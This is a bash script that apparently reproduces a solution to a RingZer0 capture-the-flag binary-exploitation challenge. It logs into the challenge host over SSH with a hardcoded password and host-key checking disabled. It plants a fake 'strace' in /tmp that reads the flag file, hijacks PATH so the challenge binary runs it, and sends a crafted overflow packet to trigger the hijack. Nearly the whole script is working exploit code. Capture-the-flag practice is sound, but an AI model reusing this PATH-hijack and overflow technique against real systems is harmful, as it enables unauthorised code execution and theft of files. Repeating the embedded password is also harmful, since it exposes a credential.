#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

NONCE="${1:?usage: verify_reproduce_nonce.sh NONCE}"

if ! command -v sshpass >/dev/null 2>&1 || ! command -v ssh >/dev/null 2>&1; then
  export DEBIAN_FRONTEND=noninteractive
  apt-get update >/tmp/rz_apt_update.log
  apt-get install -y --no-install-recommends openssh-client sshpass python3 >/tmp/rz_apt_install.log
fi

export SSHPASS="m86e99Q230W701L"
export VERIFY_NONCE="$NONCE"
sshpass -e ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/tmp/rz_known_hosts \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  -p 10183 pwnage_x86_64@challenges.ringzer0ctf.com "VERIFY_NONCE='$NONCE' bash -s" > verify_reproduce_nonce.out <<'REMOTE'
set +e
cd /home/pwnage_x86_64 || exit 1
PORT=45559
FAKE=/tmp/strace
OUT=/tmp/rz_jau_verify.out
PID=/tmp/rz_jau_verify.pid
cat > "$FAKE" <<'SH'
#!/bin/sh
echo "__VERIFY_NONCE_BEGIN__"
echo "$VERIFY_NONCE"
echo "__VERIFY_FLAG_BEGIN__"
/bin/cat /home/pwnage_x86_64/flags/chal_sploit02.txt 2>&1
echo "__VERIFY_FLAG_END__"
SH
/bin/chmod 755 "$FAKE"

( PATH="/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin" VERIFY_NONCE="$VERIFY_NONCE" ./chal_sploit02 "$PORT" > "$OUT" 2>&1 & echo $! > "$PID" )
python3 -c 'import time; time.sleep(1.0)'

python3 - <<PY
import socket, struct
port = $PORT
pkt = bytearray(b"NME " + bytes([0x48, 0x49, 0x00, 0x00]))
pkt.extend(b"A" * (0x1c - len(pkt)))
pkt.extend(struct.pack("<H", 0x43))
pkt.extend(struct.pack("<H", 0x0000))
pkt.extend(b"\n")
with socket.create_connection(("127.0.0.1", port), timeout=5) as s:
    s.sendall(pkt)
    s.settimeout(1)
    try:
        while s.recv(4096):
            pass
    except Exception:
        pass
PY

python3 -c 'import time; time.sleep(1.0)'
/bin/cat "$OUT" 2>&1
if [ -f "$PID" ]; then kill "$(/bin/cat "$PID")" 2>/dev/null; fi
REMOTE

cat verify_reproduce_nonce.out
